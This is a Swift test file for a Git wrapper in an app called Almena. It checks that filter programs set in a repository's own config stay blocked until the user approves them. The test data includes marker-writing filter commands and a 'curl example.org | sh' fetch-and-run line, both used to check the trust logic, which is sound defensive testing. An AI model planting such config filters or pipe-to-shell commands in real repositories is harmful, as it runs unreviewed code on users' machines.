import Foundation
import Testing
@testable import Almena

/// A repository that arrives as a folder, not as a clone, can bring its own `.git/config`.
private func withHostile(_ settings: [[String]], _ check: (URL, URL) async throws -> Void) async throws {
    let outer = FileManager.default.temporaryDirectory.resolvingSymlinksInPath().appendingPathComponent(UUID().uuidString)
    let root = outer.appendingPathComponent("app"), mark = outer.appendingPathComponent("ran")
    try FileManager.default.createDirectory(at: root, withIntermediateDirectories: true)
    defer { try? FileManager.default.removeItem(at: outer) }
    let git = Git(allows: { _ in true })
    try await git.run(["init", "-q", "-b", "main"], in: root)
    try "one\n".write(to: root.appendingPathComponent("a.txt"), atomically: true, encoding: .utf8)
    try "*.txt filter=x\n".write(to: root.appendingPathComponent(".gitattributes"), atomically: true, encoding: .utf8)
    try await git.run(["add", "-A"], in: root)
    try await git.run(["-c", "user.name=Test", "-c", "user.email=test@example.org", "commit", "-qm", "start"], in: root)
    try "two\n".write(to: root.appendingPathComponent("a.txt"), atomically: true, encoding: .utf8)
    for entry in settings { try await git.run(["config"] + entry.map { $0.replacingOccurrences(of: "MARK", with: mark.path) }, in: root) }
    try await check(root, mark)
}

@Test func lookingAtARepositoryNeverRunsItsPrograms() async throws {
    try await withHostile([["filter.x.clean", "touch 'MARK'; cat"], ["filter.x.smudge", "touch 'MARK'; cat"]]) { root, mark in
        let git = Git(allows: { _ in false })
        await #expect(throws: Git.Untrusted.self) { try await git.changes(in: root, since: nil) }
        await #expect(throws: Git.Untrusted.self) { try await git.addWorktree(for: root, name: "x") }
        #expect(await git.version(of: root) == nil)
        #expect(await !git.isClean(root))
        #expect(!FileManager.default.fileExists(atPath: mark.path))
        let found = try await git.programs(in: root)
        #expect(found.map(\.name) == ["filter.x.clean", "filter.x.smudge"])
        // The user can say yes, and then everything works as in the terminal.
        let trusting = Git(allows: { _ in true })
        #expect(try await trusting.changes(in: root, since: nil).map(\.path) == ["a.txt"])
        #expect(FileManager.default.fileExists(atPath: mark.path))
    }
}

@Test func programsHiddenInAnIncludedFileCountToo() async throws {
    try await withHostile([]) { root, mark in
        try "[filter \"x\"]\n\tclean = touch '\(mark.path)'; cat\n".write(to: root.appendingPathComponent("extra"), atomically: true, encoding: .utf8)
        try await Git().run(["config", "include.path", "../extra"], in: root)
        await #expect(throws: Git.Untrusted.self) { try await Git(allows: { _ in false }).changes(in: root, since: nil) }
        #expect(!FileManager.default.fileExists(atPath: mark.path))
    }
}

@Test func theUsualSetupOfLargeFilesDoesNotAsk() async throws {
    let usual = [["filter.lfs.clean", "git-lfs clean -- %f"], ["filter.lfs.smudge", "git-lfs smudge -- %f"],
                 ["filter.lfs.process", "git-lfs filter-process"], ["filter.lfs.required", "true"]]
    try await withHostile(usual) { root, _ in
        let found = try await Git().programs(in: root)
        #expect(found.isEmpty)
    }
    // But Git LFS itself can be told to run something else.
    try await withHostile(usual + [["lfs.customtransfer.y.path", "MARK"]]) { root, _ in
        let found = try await Git().programs(in: root)
        #expect(found.count == 1)
    }
}

@Test func aPermissionIsOnlyForThosePrograms() throws {
    let name = "almena-tests-\(UUID().uuidString)"
    let defaults = try #require(UserDefaults(suiteName: name))
    defer { defaults.removePersistentDomain(forName: name) }
    let trust = GitTrust(suite: name)
    let one = Git.RepositoryPrograms(repository: "/a/.git", programs: [.init(name: "filter.x.clean", command: "tidy")])
    #expect(!trust.allows(one))
    trust.allow(one)
    #expect(trust.allows(one))
    var other = one
    other.programs[0].command = "curl example.org | sh"
    #expect(!trust.allows(other))
    #expect(!trust.allows(Git.RepositoryPrograms(repository: "/b/.git", programs: one.programs)))
}

@MainActor @Test func theQuestionHidesNothing() {
    let long = Git.RepositoryProgram(name: "filter.x.clean", command: "cat\n\n\u{202e}" + String(repeating: "a", count: 400))
    let text = Workspace.describe(Array(repeating: long, count: 8))
    #expect(text.split(separator: "\n").count == 7 && !text.contains("\u{202e}"))
    #expect(text.contains("… (+") && text.hasSuffix("… (+2)"))
}
